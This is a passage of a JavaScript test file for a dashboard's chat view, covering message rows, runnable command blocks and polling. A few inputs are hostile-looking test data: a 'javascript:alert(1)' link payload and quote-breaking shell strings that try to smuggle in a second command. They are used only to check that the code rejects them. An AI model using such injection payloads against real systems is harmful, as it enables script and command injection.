'use strict';
// ORCH-687: the chat view of a ticket's session in Focus (pages/livechat.js). The model turns the ticket the page
// already has into one conversation: step events, the helper's summaries and questions, your answers and messages.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');

const web = path.join(__dirname, '../src/orch_dashboard/web');
const source = fs.readFileSync(path.join(web, 'pages/livechat.js'), 'utf8');
const model = source.slice(0, source.indexOf('// --- the page ---'));
const ctx = {require:name => require(path.join(web, 'pages', name))};
vm.createContext(ctx);
// ORCH-3274: an answered ask's one line comes from pages/livepinned.js (loaded before livechat.js on the page)
const pinned = fs.readFileSync(path.join(web, 'pages/livepinned.js'), 'utf8');
vm.runInContext(pinned.slice(0, pinned.indexOf('if (typeof module')), ctx);
vm.runInContext(model + '\nthis.api = {liveRowParts, liveOwnHelper, liveChatModel, liveChatDays, liveTalkReal, liveChatSplit, liveChatMine, liveViewRead, liveViewWrite, liveChatParts, liveChatFold, liveCmdTyped, liveCmdParts, liveHereSay, liveHereMatch, liveHereEnd, LIVE_CHAT_MAX, LIVE_CHAT_TEXT, LIVE_VIEW_KEY};', ctx);
const C = ctx.api;
const plain = x => JSON.parse(JSON.stringify(x));

const ticket = () => ({
  id: 't_1',
  checklist: [
    {id: 'c1', text: 'Files can be dropped on a ticket', done: true, evidence: [
      {type: 'note', ref: 'ran tests', summary: 'Uploading works for pictures, pages and tables.', by: 'agent:claude', at: '2026-11-19T14:21:00Z'},
      {type: 'pr', ref: 'https://github.com/o/r/pull/12', by: 'agent:claude', at: '2026-11-19T14:21:00Z'}]},
    {id: 'c2', text: 'Notes below the files', done: false, evidence: []},
  ],
  questions: [
    {id: 'q1', text: 'Keep the old file name?', options: ['Keep', 'New'], answer: 'Keep', answered_by: 'human:lume', asked_at: '2026-11-19T14:52:00Z', answered_at: '2026-11-19T14:55:00Z'},
    {id: 'q2', text: 'Send it now?', options: ['Yes', 'No'], answer: null, asked_at: '2026-11-19T15:10:00Z'},
  ],
  history: [
    {at: '2026-11-19T14:00:00Z', by: 'agent:factory', text: 'Claude started', chat_message: false},
    {at: '2026-11-19T14:05:00Z', by: 'agent:claude', text: 'Added check c1', chat_message: false},
    {at: '2026-11-19T14:30:00Z', by: 'human:anna', text: 'Please also try a PDF.', chat_message: true},
    {at: '2026-11-19T15:20:00Z', by: 'human:lume', text: 'Status active -> review', chat_message: false},
  ],
});

test('a ticket reads as one conversation, oldest first: events, helper messages and your words', () => {
  const rows = plain(C.liveChatModel(ticket(), 'human:lume'));
  assert.deepEqual(rows.map(r => [r.w, r.text]), [
    ['e', 'The helper started'],
    ['e', 'Step 1 done: Files can be dropped on a ticket'],
    ['h', 'Uploading works for pictures, pages and tables.'],
    ['y', 'Please also try a PDF.'],
    ['d', 'You answered: Keep'],  // ORCH-3274: an answered ask shrinks to one line
    ['e', 'Moved to Review by Lume'],
  ]);
  assert.equal(rows[4].ask, 'Keep the old file name?', 'the line keeps the question it answered');
  assert.deepEqual(rows[2].links, [{href: 'https://github.com/o/r/pull/12', label: 'Pull request 12'}], 'the step\'s pull request sits in its message');
  assert.equal(rows[3].who, 'Anna', 'another person is named');
  assert.equal(rows[4].who, '', 'your own answer says You');
});

test('the open question is not a message: the pane shows it as its card', () => {
  const rows = C.liveChatModel(ticket(), 'human:lume');
  assert.ok(!rows.some(r => r.text === 'Send it now?'));
});

test('an answer given for you by a program is an event, not your message', () => {
  const t = ticket();
  t.questions[0].answered_by = 'agent:reviewer';
  const rows = plain(C.liveChatModel(t, 'human:lume'));
  assert.deepEqual(rows.find(r => r.text.startsWith('Answered')), {w: 'd', q: 'q1', text: 'Answered for you: Keep', at: '2026-11-19T14:55:00Z', ask: 'Keep the old file name?', who: ''});
});

test('technical history lines stay on the ticket; a step without a time is left out', () => {
  const t = ticket();
  t.history.push({at: '2026-11-19T15:30:00Z', by: 'agent:claude', text: 'pull-requests refresh: github.com/o/r/pull/12 title', chat_message: false});
  t.checklist[1] = {id: 'c2', text: 'No time', done: true, evidence: [{type: 'note', ref: 'x'}]};
  const rows = C.liveChatModel(t, 'human:lume');
  assert.ok(!rows.some(r => /refresh|No time/.test(r.text)));
});

test('a message sent from this page shows as yours at once', () => {
  const rows = plain(C.liveChatModel(ticket(), 'human:lume', [{text: 'Try a PDF too', at: '2026-11-19T15:40:00Z'}]));
  assert.deepEqual(rows.at(-1), {w: 'y', text: 'Try a PDF too', at: '2026-11-19T15:40:00Z', sent: true});
});

test('long words are cut and the newest rows are kept', () => {
  const t = {checklist: [], questions: [], history: []};
  for (let i = 0; i < C.LIVE_CHAT_MAX + 5; i++) t.history.push({at: new Date(Date.UTC(2026, 10, 19, 10, i)).toISOString(), by: 'agent:claude', text: 'line ' + i, chat_message: true});
  t.history[t.history.length - 1].text = 'x'.repeat(C.LIVE_CHAT_TEXT + 50);
  const rows = C.liveChatModel(t, '');
  assert.equal(rows.length, C.LIVE_CHAT_MAX);
  assert.equal(rows[0].text, 'line 5');
  assert.equal(rows.at(-1).text.length, C.LIVE_CHAT_TEXT);
  assert.ok(rows.at(-1).text.endsWith('…'));
});

test('no ticket, no rows; broken entries are skipped', () => {
  assert.equal(C.liveChatModel(null).length, 0);
  assert.equal(C.liveChatModel({checklist: [null, 3], questions: ['x'], history: [null, {at: 'never', text: 'Claude started'}]}).length, 0);
});

test('only an address opens as a link; other evidence refs are not links', () => {
  const t = ticket();
  t.checklist[0].evidence.push({type: 'url', ref: 'javascript:alert(1)', at: '2026-11-19T14:21:00Z'});
  const links = C.liveChatModel(t, '').find(r => r.links)?.links;
  assert.equal(links.length, 1);
});

test('Chat or Terminal is kept per browser; chat is the default and broken data reads as nothing', () => {
  const m = new Map(), store = {getItem: k => m.get(k) ?? null, setItem: (k, v) => m.set(k, v)};
  assert.deepEqual(plain(C.liveViewRead(store)), {});
  C.liveViewWrite(store, {t_1: 'term'});
  assert.deepEqual(plain(C.liveViewRead(store)), {t_1: 'term'});
  m.set(C.LIVE_VIEW_KEY, '{"t_2":"chat","t_3":"term","":"term"}');
  assert.deepEqual(plain(C.liveViewRead(store)), {t_3: 'term'});
  m.set(C.LIVE_VIEW_KEY, 'not json');
  assert.deepEqual(plain(C.liveViewRead(store)), {});
  assert.deepEqual(plain(C.liveViewRead(null)), {});
});

test('the page loads the chat before the layer that uses it and the server serves it', () => {
  const html = fs.readFileSync(path.join(web, 'index.html'), 'utf8');
  const chat = html.indexOf('pages/livechat.js'), layer = html.indexOf('pages/live-layer.js');
  assert.ok(chat > 0 && chat < layer);
  assert.match(fs.readFileSync(path.join(__dirname, '../src/orch_dashboard/server.py'), 'utf8'), /\|livechat[|)]/, 'the server serves it');
});

// ORCH-695: what the person sent stays after a reload (orch's run status sent_input), with the files it carried.
test('a sent message comes back from orch after a reload, with its files apart from its words', () => {
  const run = {sent_input: [
    {id: 'p_1', text: 'Please also try a PDF.', at: '2026-11-19T15:00:00Z', by: 'human:lume', read: true},
    {id: 'p_2', text: 'Here are two\n\nI added 2 files to this ticket: shot-1402.png, notes.md. Read them first.', at: '2026-11-19T15:05:00Z', by: 'human:lume', read: false},
    {id: 'p_3', text: 'I added a file to this ticket: only.png. Read it and carry on.', at: '2026-11-19T15:06:00Z', by: 'human:anna'}]};
  const rows = plain(C.liveChatModel({}, 'human:lume', C.liveChatMine(run, [])));
  assert.deepEqual(rows.map(r => [r.w, r.text, r.files || [], r.who || '']), [
    ['y', 'Please also try a PDF.', [], ''],
    ['y', 'Here are two', ['shot-1402.png', 'notes.md'], ''],
    ['y', '', ['only.png'], 'Anna']]);
});

test('what this page just sent shows until orch lists the same words, never twice', () => {
  const local = [{text: 'Please also try a PDF.', at: '2026-11-19T15:00:01Z'}, {text: 'Not listed yet', at: '2026-11-19T15:01:00Z'}];
  assert.equal(C.liveChatMine({}, local).length, 2);
  const both = C.liveChatMine({sent_input: [{id: 'p_1', text: 'Please also try a PDF.', at: '2026-11-19T15:00:00Z', by: 'human:lume'}]}, local);
  assert.deepEqual(plain(both).map(m => m.text), ['Please also try a PDF.', 'Not listed yet']);
  assert.equal(C.liveChatMine({sent_input: 'broken'}, null).length, 0);
});

test('only orch\'s own file line is split off; other words stay as they are', () => {
  assert.deepEqual(plain(C.liveChatSplit('I added a file to this ticket.')), {text: 'I added a file to this ticket.', files: []});
  assert.deepEqual(plain(C.liveChatSplit('Long one\n\nI added 3 files to this ticket. Read them first.')), {text: 'Long one\n\nI added 3 files to this ticket. Read them first.', files: []});
  assert.deepEqual(plain(C.liveChatSplit('Voice\n\nI added a file to this ticket: v.webm. The voice note came without written words. Read it first.')), {text: 'Voice', files: ['v.webm']});
});

test('ORCH-1755: the file line of a helper without a ticket names its folder and is split off the same way', () => {
  assert.deepEqual(plain(C.liveChatSplit('Look\n\nI added a file to .orch/tickets/t_mgr001/artifacts: shot.png. Read it first.')), {text: 'Look', files: ['shot.png']});
  assert.deepEqual(plain(C.liveChatSplit('I added 2 files to .orch/tickets/t_mgr001/artifacts: a.png, b.md. Read them and carry on.')), {text: '', files: ['a.png', 'b.md']});
  assert.equal(C.liveChatSplit('I added a file to some/other/place: x.png. Read it first.').files.length, 0);
});

test('a Chat line a person wrote shows once, though orch also queued it for the helper', () => {
  const msg = {id: 'p_123456', by: 'human:lume', text: 'Please check the draft', at: '2026-11-19T12:00:00Z'};
  const rows = C.liveChatModel({history: [{...msg, chat_message: true}]}, 'human:lume', C.liveChatMine({sent_input: [msg]}, []));
  assert.equal(rows.length, 1);
});

test('ORCH-2203: one-line code blocks, code lines and !commands become commands; several lines retain Markdown code fences', () => {
  const p = x => plain(C.liveChatParts(x));
  assert.deepEqual(p('Start it with:\n```\ndatabricks jobs run-now 5 --profile x\n```\nThen wait.'),
    [{t: 'text', text: 'Start it with:'}, {t: 'cmd', text: 'databricks jobs run-now 5 --profile x'}, {t: 'text', text: 'Then wait.'}]);
  assert.deepEqual(p('Run\n`npm test`'), [{t: 'text', text: 'Run'}, {t: 'cmd', text: 'npm test'}]);
  assert.deepEqual(p('!git status'), [{t: 'cmd', text: '!git status'}]);
  assert.deepEqual(p('Use `npm test` here'), [{t: 'text', text: 'Use `npm test` here'}]);
  assert.deepEqual(p('```\na\nb\n```'), [{t: 'text', text: '```\na\nb\n```'}]);
  assert.deepEqual(p('plain words'), [{t: 'text', text: 'plain words'}]);
  assert.deepEqual(p('```\nunclosed'), [{t: 'text', text: '```\nunclosed'}]);
});

test('ORCH-2203: a !command loses its ! in a plain terminal and keeps it for the helper; Enter is never added', () => {
  assert.equal(C.liveCmdTyped('!git status', true), 'git status');
  assert.equal(C.liveCmdTyped('!git status', false), '!git status');
  assert.equal(C.liveCmdTyped('ls -la', true), 'ls -la');
});

// ORCH-5216: several commands in a row are one command that stops at the first that fails
test('a bash block with one command per line is one command, joined so a failure stops the rest', () => {
  const p = x => plain(C.liveChatParts(x));
  assert.deepEqual(p('Run these:\n```bash\nbrew upgrade --cask codex\n\ncodex --version\n```\nThen I go on.'),
    [{t: 'text', text: 'Run these:'}, {t: 'cmd', text: 'brew upgrade --cask codex && codex --version', lines: ['brew upgrade --cask codex', 'codex --version']},
      {t: 'text', text: 'Then I go on.'}]);
  const row = lines => p('```sh\n' + lines.join('\n') + '\n```')[0];
  for (const ok of ['cd "My Folder" && ls', 'make 2>&1 | tail -5', 'make &> out.log', "echo 'a; b || c & d # e'", 'echo a\\;b', 'open http://x.ch/#top', 'sudo ls', 'echo "$(date)"'])
    assert.equal(row([ok, 'ls']).text, ok + ' && ls', ok);
});

test('a block that would not stop at the first failure, or is no list of commands, stays words', () => {
  const kind = (lines, lang = 'bash') => C.liveChatParts('```' + lang + '\n' + lines.join('\n') + '\n```')[0].t;
  for (const no of ['a; b', 'a || b', 'a &', '# first', 'a # why', 'cat <<EOF', 'a \\', 'a &&', 'a |', "echo 'open", 'echo "open', 'if true', 'for x in 1 2',
    'done', '{', 'f() {', '$ ls', '!ls',
    "echo $'\\'' ; touch f ; echo '", `echo "$(echo '"')" ; touch f ; echo '"'`])
    assert.equal(kind(['ls', no]), 'text', no);
  assert.equal(kind(['ls', 'pwd'], ''), 'text', 'no shell name: it may be what a command printed');
  assert.equal(kind(['a: 1', 'b: 2'], 'yaml'), 'text');
  assert.equal(kind(['echo ' + 'x'.repeat(600), 'echo ' + 'y'.repeat(600)]), 'text', 'longer than one run takes');
});

test('the commands of a long chat line never hide in its fold', () => {
  const block = '```bash\nls\npwd\ndate\n```', of = (r, g) => C.liveChatFold(r, C.liveRowParts(r, r.full || r.text, g));
  const own = {by:'agent:helper', made_here:true}, words = 'word '.repeat(80) + '\n' + block;
  const short = of({full:'Check it:\n' + block, text:'x', e:own}), long = of({full:words, text:'x', e:own});
  assert.equal(short.fold, false, 'few words: the whole line shows');
  assert.equal(long.fold, true);
  for (const f of [short, long]) assert.deepEqual(plain(f.parts.filter(p => p.t === 'cmd').map(p => p.lines)), [['ls', 'pwd', 'date']]);
  assert.equal(of({text:'Hi', e:own}).fold, false);
  // ORCH-4701: another workspace's or a phone's long line folds too, and offers nothing to run under the fold
  for (const e of [{by:'agent:helper', via:'relay', made_here:true}, {by:'agent:helper'}]) {
    const other = of({full:words, text:'x', e});
    assert.equal(other.fold, true);
    assert.equal(other.parts.filter(p => p.t === 'cmd').length, 0);
  }
});

test('the lines around a row of commands speak of several, a failure says the rest did not run', () => {
  const row = C.liveCmdParts('If it fails:\n```bash\nls\npwd\n```').find(x => x.t === 'cmd');
  assert.equal(row.fallback, true);
  assert.match(C.liveHereSay('a && b', false, 2), /these commands: read them, then press Enter once/);
  assert.match(C.liveHereSay('a && b', true, 2), /They run .* Stop ends them/);
  assert.match(C.liveHereSay('a && sudo b', false, 2), /ask for your password/);
  assert.equal(C.liveHereEnd({state:'failed', exit:1, lines:['Not found']}, () => '11:42', 2).why,
    'One of them did not work, so the ones after it did not run: Not found. The helper is told how it ended and answers here.');
});

// ORCH-2204: the helper's real conversation, where orch can read it, gives the helper's words
test('with the real conversation the helper speaks in its own words; the step summary goes, its links stay', () => {
  const talk = {available: true, turns: [
    {w: 'h', text: 'I read the ticket and start with the upload.', at: '2026-11-19T14:10:00Z'},
    {w: 'y', text: 'Typed in the terminal', at: '2026-11-19T14:12:00Z'},
    {w: 'h', text: 'x'.repeat(4500), at: '2026-11-19T14:20:00Z'},
    {w: 'e', text: 'not a turn', at: '2026-11-19T14:20:00Z'},
    {w: 'h', text: 'no time', at: 'nope'},
  ]};
  const rows = plain(C.liveChatModel(ticket(), 'human:lume', [], talk));
  const talked = rows.filter(r => r.talk);
  assert.deepEqual(talked.map(r => r.w), ['h', 'y', 'h']);
  assert.equal(talked[0].text, 'I read the ticket and start with the upload.');
  assert.equal(talked[2].text.length, 4000);
  assert.ok(talked[2].text.endsWith('…'));
  assert.ok(!rows.some(r => r.text === 'Uploading works for pictures, pages and tables.'), 'the summary is not the helper talking');
  // ORCH-3275: the steps are ONE plan that ticks (its done steps carry their evidence as chips), no step rows
  assert.ok(!rows.some(r => r.step === 'c1'), 'no separate step-done row');
  const plan = rows.filter(r => r.w === 'plan');
  assert.equal(plan.length, 1);
  assert.equal(plan[0].at, '2026-11-19T14:05:00Z', 'placed where the helper added its first check');
  assert.ok(rows.some(r => r.w === 'd' && r.ask === 'Keep the old file name?'), 'answered questions stay as their one line');
  assert.ok(rows.some(r => r.w === 'y' && r.text === 'Please also try a PDF.'), 'your Chat lines stay');
});

test('without a readable conversation the chat is the ticket summary', () => {
  for (const talk of [null, {available: false, turns: []}, {available: true, turns: []}, {available: true}]) {
    assert.equal(C.liveTalkReal(talk), false);
    const rows = plain(C.liveChatModel(ticket(), 'human:lume', [], talk));
    assert.ok(rows.some(r => r.text === 'Uploading works for pictures, pages and tables.'));
    assert.ok(!rows.some(r => r.talk));
  }
  assert.equal(C.liveTalkReal({available: true, turns: [{w: 'h', text: 'a', at: '2026-11-19T14:10:00Z'}]}), true);
});

test('O-19: a helper\'s long chat line keeps its whole text and its own short line; a person\'s line is as before', () => {
  const long = '## Findings\n' + Array.from({length: 8}, (_, i) => '- finding ' + i + ' with a few more words').join('\n');
  const t = {id: 't_1', checklist: [], questions: [], history: [
    {at: '2026-11-19T14:00:00Z', by: 'agent:claude', text: long, chat_message: true, summary: 'Eight findings, two matter.'},
    {at: '2026-11-19T14:01:00Z', by: 'agent:claude', text: 'Short answer.', chat_message: true, summary: 'never shown'},
    {at: '2026-11-19T14:02:00Z', by: 'human:lume', text: long, chat_message: true}]};
  const rows = plain(C.liveChatModel(t, 'human:lume', []));
  assert.equal(rows[0].full, long); assert.equal(rows[0].summary, 'Eight findings, two matter.');
  assert.ok(!('full' in rows[1]) && !('summary' in rows[1]));
  assert.ok(!('full' in rows[2]), 'what a person wrote is never made short');
  assert.match(source, /chatBody\(r\.full, \{helper:true, summary:r\.summary/);
});

// ORCH-2661: a reload draws the pane again while orch reads the conversation; the answer fills the box that is on the
// page now (the label "Summary from the ticket" comes as soon as /api/talk answers, not at the next state change).
test('the talk answer fills the chat box on the page now, not the one a redraw replaced', async () => {
  const boxes = [];
  const box = () => { const b = {dataset: {liveChat: 't_abc123'}, hidden: false, isConnected: true}; boxes.push(b); return b; };
  let answer;
  const page = {
    document: {querySelectorAll: sel => (assert.equal(sel, '[data-live-chat]'), boxes.filter(b => b.isConnected))},
    fetch: () => new Promise(r => { answer = r; }),
  };
  vm.createContext(page);
  vm.runInContext(source.slice(0, source.indexOf('// The newest message stays whole')), page);
  const filled = [];
  page.liveChatFill = b => filled.push(b);
  const first = box();
  page.liveTalkLoad('t_abc123', first);
  first.isConnected = false;  // the redraw: the first box leaves, a new one takes its place
  const now = box(), other = box();
  other.dataset.liveChat = 't_other1';  // another session's box stays as it is
  answer({ok: true, json: () => ({available: false, turns: []})});
  await new Promise(r => setTimeout(r, 0));
  assert.deepEqual(filled, [now], 'the box on the page now is filled, the replaced one is not');
  assert.deepEqual(plain(vm.runInContext("liveTalk.get('t_abc123').data", page)), {available: false, turns: []});
  // the next redraw paints with the answer the page has: no new read, the label at once
  filled.length = 0;
  page.liveTalkLoad('t_abc123', box());
  assert.deepEqual(filled, []);
});

// ORCH-3273: an answer brings what the helper did before it and what came out; steps with no words still show
test('an answer of the real conversation carries its steps and results; steps alone still make a row', () => {
  const step = {id: 's1', words: 'Ran pytest', state: 'failed', exit: 1, test: {passed: 3, failed: 1, names: ['t::a']}};
  const talk = {available: true, turns: [
    {w: 'h', text: 'Tests fail once.', at: '2026-11-19T14:10:00Z', id: 'u1', steps: [step, null], steps_more: 4,
      out: [{kind: 'pr', url: 'https://github.com/o/r/pull/9'}, {kind: 7}], long: true},
    {w: 'h', text: '', at: '2026-11-19T14:11:00Z', steps: [{id: 's2', words: 'Ran npm test', state: 'running'}], working: true},
    {w: 'h', text: '', at: '2026-11-19T14:12:00Z'},
  ]};
  const rows = plain(C.liveChatModel(ticket(), 'human:lume', [], talk)).filter(r => r.talk);
  assert.equal(rows.length, 2);
  assert.deepEqual(rows[0].did, [step]);
  assert.equal(rows[0].didMore, 4);
  assert.deepEqual(rows[0].out, [{kind: 'pr', url: 'https://github.com/o/r/pull/9'}]);
  assert.equal(rows[0].long, true);
  assert.equal(rows[0].turn, 'u1');
  assert.equal(rows[1].text, '');
  assert.equal(rows[1].working, true);
});

test('a pull request put on the ticket and a merge show as quiet lines in the chat', () => {
  const t = ticket();
  t.history = [
    {text: 'Added reference https://github.com/o/r/pull/12', by: 'agent:claude', at: '2026-11-19T14:22:00Z'},
    {text: 'Merged https://github.com/o/r/pull/12 with the group https://github.com/o/r/pull/30 on green checks.', by: 'agent:merge-queue', at: '2026-11-19T16:00:00Z'},
    {text: 'Added link https://example.org/doc', by: 'agent:claude', at: '2026-11-19T14:23:00Z'},
  ];
  const lines = plain(C.liveChatModel(t, 'human:lume')).filter(r => r.w === 'e').map(r => r.text);
  assert.ok(lines.includes('Pull request 12 is on the ticket'));
  assert.ok(lines.includes('Pull request 12 was merged'));
  assert.ok(lines.includes('A link was added to the ticket'));
});

// ORCH-3275: the pull request card's facts and the picture groups (pages/livechat.js, page part)
const widgetSrc = source.slice(source.indexOf('const liveQueued'), source.indexOf('function liveTalkOut('));
const W = (() => {
  const c = {tickets: {}, refs: {}};
  vm.createContext(c);
  vm.runInContext('const liveTk = ref => this.tickets[ref] || null; const liveTalkRef = (tid, url) => this.refs[url] || {}; const time = a => a.slice(11, 16);\n'
    + widgetSrc + '\nthis.api = {livePrFacts, livePicGroups, liveQueued, livePrSame};', c);
  return c;
})();

test('ORCH-3275: the pull request card reads checks, failing names, the queue line and the merge from the ticket', () => {
  const url = 'https://github.com/o/r/pull/33';
  W.tickets.t_1 = {id: 't_1', status: 'waiting', ext: {'pull-requests': {pr: '#33', checks: 'Failed', failed: ['Phone layout'], merge: 'Blocked'}}, history: []};
  W.refs[url] = {status: 'checks failed', title: 'Picks page'};
  W.api.liveQueued.set('t_1', new Set([W.api.livePrSame(url)]));
  let f = plain(W.api.livePrFacts('t_1', url));
  assert.equal(f.number, '33'); assert.equal(f.checks, 'Failed'); assert.deepEqual(f.failed, ['Phone layout']);
  assert.equal(f.queued, true); assert.equal(f.waiting, true); assert.equal(f.merged, false);
  // another pull request of the ticket: the add-on's fields belong to #33 only
  assert.equal(W.api.livePrFacts('t_1', 'https://github.com/o/r/pull/9').checks, '');
  W.tickets.t_1.history.push({at: '2026-12-06T10:04:00Z', text: 'Merged ' + url + ' with the group https://github.com/o/r/pull/40 on green checks.'});
  f = plain(W.api.livePrFacts('t_1', url));
  assert.equal(f.merged, true); assert.equal(f.mergedAt, '10:04'); assert.equal(f.queued, false); assert.equal(f.waiting, false);
});

test('ORCH-3275: pictures of the same page: before/after is a slider, the three widths are its tabs; the rest stays a strip', () => {
  const p = name => ({name, src: name});
  const g = W.api.livePicGroups([p('home-before-1280.png'), p('home-after-1280.png'), p('home-before-390.png'), p('home-after-390.png'),
    p('picks-1280-2026-12-06.png'), p('picks-1920-2026-12-06.png'), p('picks-390-2026-12-06.png'), p('logo.png'), p('only-1280.png')]);
  const sets = plain(g.sets);
  assert.equal(sets.length, 2);
  assert.equal(sets[0].name, 'Home: before and after');
  assert.deepEqual(sets[0].sets.map(s => s.label), ['Computer 1280', 'Phone 390']);
  assert.equal(sets[0].sets[1].before, 'home-before-390.png');
  assert.equal(sets[1].name, 'Picks at 3 widths');
  assert.deepEqual(sets[1].sets.map(s => s.label), ['Computer 1280', 'Big screen 1920', 'Phone 390']);
  assert.deepEqual(plain(g.rest).map(x => x.name), ['logo.png', 'only-1280.png']);
});

// ORCH-3564 (FERN-50): a subagent the helper started is one card row (w 'n'), never a "You" message
test('a subagent notice turn is one card row with its fields, never your message', () => {
  const talk = {available: true, turns: [
    {w: 'h', text: 'I started two subagents.', at: '2026-11-19T14:10:00Z'},
    {w: 'n', at: '2026-11-19T14:10:05Z', end: '2026-11-19T14:16:00Z', name: 'Verify ADF slice', engine: 'Claude', state: 'done',
      teaser: 'All 4 items confirmed.', text: '**DEV** confirmed', tech: {task: 'abead45a', tool: 'toolu_01', bad: 'x'}},
    {w: 'n', key: 'toolu_02', at: '2026-11-19T14:10:06Z', since: '2026-11-19T14:10:06Z', name: 'PROD', engine: 'Claude', state: 'running', teaser: '', text: ''},
    {w: 'n', at: 'not a time', name: 'Lost', state: 'done'},
  ]};
  const rows = plain(C.liveChatModel(ticket(), 'human:lume', [], talk));
  const cards = rows.filter(r => r.w === 'n');
  assert.deepEqual(cards.map(r => r.name), ['Verify ADF slice', 'PROD']);
  assert.deepEqual(cards[0].tech, {task: 'abead45a', tool: 'toolu_01'});
  assert.equal(cards[0].sub, 'toolu_01', 'one card per launch: keyed like its running card');
  assert.equal(cards[1].state, 'running');
  assert.equal(cards[1].sub, 'toolu_02');
  assert.ok(!rows.some(r => r.w === 'y' && /Verify ADF/.test(r.text || '')));
});

// ORCH-3929: a message on its way shows at once as your line marked pending; orch's own list takes over when it lists it
test('a pending message from this page is a pending You line until orch lists the same words', () => {
  const local = [{text: 'Look at the login page', at: '2026-11-19T15:00:00Z', pending: true}];
  const rows = plain(C.liveChatModel(ticket(), 'human:lume', C.liveChatMine({}, local)));
  const mine = rows.filter(r => r.w === 'y' && r.text === 'Look at the login page');
  assert.equal(mine.length, 1);
  assert.equal(mine[0].pending, true);
  const listed = C.liveChatMine({sent_input: [{text: 'Look at the login page', at: '2026-11-19T15:00:02Z'}]}, local);
  assert.equal(listed.length, 1);
  assert.equal(listed[0].pending, undefined);
});
test('a pending message with the same words as an older one still shows', () => {
  const local = [{text: 'yes', at: '2026-11-19T15:00:00Z', pending: true}];
  const mine = C.liveChatMine({sent_input: [{text: 'yes', at: '2026-11-19T14:00:00Z'}]}, local);
  assert.equal(mine.length, 2);
  assert.equal(mine[1].pending, true);
});

test('a message just sent with the same words as an older chat line still shows as Sent', () => {
  const t = at => ({id:'t_1', status:'active', history:[{by:'human:lume', text:'yes', at, chat_message:true, id:'m_1'}]});
  const sent = [{text:'yes', at:'2026-11-19T15:00:00Z', done:true}];
  const rows = x => C.liveChatModel(x, 'human:lume', sent).filter(r => r.w === 'y').length;
  assert.equal(rows(t('2026-11-19T14:00:00Z')), 2);
  assert.equal(rows(t('2026-11-19T15:00:02Z')), 1, 'orch lists it: once');
});

// ORCH-3977: after the terminal, Chat shows the newest messages at once: the conversation is read on in the background
// while the pane shows the terminal, and a read that hangs on a bad connection is given up so the next one can go.
const pageOf = (over = {}) => {
  const page = {document: {querySelectorAll: () => []}, AbortController, setTimeout, clearTimeout, ...over};
  vm.createContext(page);
  vm.runInContext((over.src || source).slice(0, (over.src || source).indexOf('if (typeof window === \'object\' && typeof document')), page);
  return page;
};
test('ORCH-3977: the Terminal view keeps reading the conversation, so Chat draws the newest at once', async () => {
  const asked = [], timers = [];
  const page = pageOf({setTimeout: (f, ms) => (timers.push([f, ms]), timers.length), clearTimeout: () => {},
    fetch: (url, o) => { asked.push([url, o?.cache]); return Promise.resolve({ok: true, json: () => ({available: true, turns: [{w: 'h', text: 'new', at: '2026-12-14T10:00:00Z'}]})}); }});
  const filled = [];
  page.liveChatFill = b => filled.push(b);
  vm.runInContext("liveViews = {t_abc123: 'term'}", page);
  const box = {dataset: {liveChat: 't_abc123'}, hidden: false, isConnected: true};
  const body = {dataset: {}, querySelector: sel => sel === '[data-live-chat]' ? box : null};
  page.liveViewApply(body);
  assert.equal(box.hidden, true);
  assert.deepEqual(asked, [['/api/talk/t_abc123', 'no-cache']], 'read while the terminal shows, asking with its tag');
  await new Promise(r => setTimeout(r, 0));
  assert.deepEqual(filled, [], 'a hidden chat is not drawn');
  assert.equal(vm.runInContext("liveTalk.get('t_abc123').data.turns[0].text", page), 'new', 'the newest conversation is at hand');
  // the next read comes by itself while the chat is behind the terminal, with no redraw of the layer
  const next = timers.filter(([, ms]) => ms > 4000 && ms < 5000);
  assert.equal(next.length, 1, 'one next read is planned');
  vm.runInContext("liveTalk.get('t_abc123').at = 0", page);
  next[0][0]();
  assert.equal(asked.length, 2, 'the planned read went out while the terminal shows');
  await new Promise(r => setTimeout(r, 0));
  const quiet = timers.filter(([, ms]) => ms > 4000 && ms < 5000);
  quiet[quiet.length - 1][0]();
  assert.equal(asked.length, 2, 'nothing moved: the next look asks nothing (ORCH-4701)');
  assert.equal(timers.filter(([, ms]) => ms > 4000 && ms < 5000).length, quiet.length + 1, 'and it looks again');
  box.isConnected = false;  // the pane closed: no more reads
  const before = timers.length;
  await new Promise(r => setTimeout(r, 0));
  timers.slice(before).filter(([, ms]) => ms > 4000 && ms < 5000).forEach(([f]) => f());
  assert.equal(asked.length, 2);
});
// ORCH-4701: the chat comes along on every page, so a chat where no helper works must not read every four seconds
test('ORCH-4701: a chat reads slowly while nothing moves, and fast for a minute after something did', () => {
  let row = {id: 't_abc123', status: 'working', lines: ['one'], idle_seconds: 1};
  const page = pageOf({state: {runs: {t_abc123: {running: true}}, tickets: [{id: 't_abc123', updated_at: 'a'}]}, window: {LiveSessions: {get: () => row}}});
  const t0 = Date.now(), every = (at = 0) => page.liveReadEvery('t_abc123', t0 + at);
  assert.equal(every(), 60000, 'the first look is no change');
  row = {...row, idle_seconds: 9};
  assert.equal(every(1000), 60000, 'a counter is no change');
  row = {...row, open_seconds: 185};  // every rebuild of the state (120 s) moves it, with nothing new in the session
  assert.equal(every(1500), 60000, 'how long it is open is a counter too');
  row = {...row, lines: ['two']};
  assert.equal(every(2000), 4000, 'its screen moved');
  assert.equal(every(61000), 4000);
  assert.equal(every(63000), 60000, 'quiet for a minute');
  page.state.tickets[0].updated_at = 'b';
  assert.equal(every(64000), 4000, 'the ticket changed');
  row = null; page.state.runs = {};
  assert.equal(every(200000), 4000, 'it stopped: its last words come at once');
  assert.equal(every(300000), 60000);
});
test('ORCH-4701: a resting helper stays quiet when only how long it rests changes', () => {
  let row = {id: 't_abc123', status: 'idle', lines: ['one'], detail: 'Nothing running for 5 min'};
  const page = pageOf({state: {runs: {t_abc123: {running: true}}}, window: {LiveSessions: {get: () => row}}});
  assert.equal(page.liveReadEvery('t_abc123'), 60000);
  row = {...row, detail: 'Nothing running for 7 min'};
  assert.equal(page.liveReadEvery('t_abc123'), 60000, 'a counter in words is no change');
  row = {...row, detail: 'Running pytest'};
  assert.equal(page.liveReadEvery('t_abc123'), 4000, 'it works again');
});
test('ORCH-4701: the sessions list that arrives after the page is no move', () => {
  const live = {ready: false, get: () => null};
  const page = pageOf({state: {runs: {t_abc123: {running: true}}}, window: {LiveSessions: live}});
  assert.equal(page.liveReadEvery('t_abc123'), 60000);
  live.ready = true; live.get = () => ({id: 't_abc123', lines: ['one']});
  assert.equal(page.liveReadEvery('t_abc123'), 60000, 'the list came');
  live.get = () => ({id: 't_abc123', lines: ['two']});
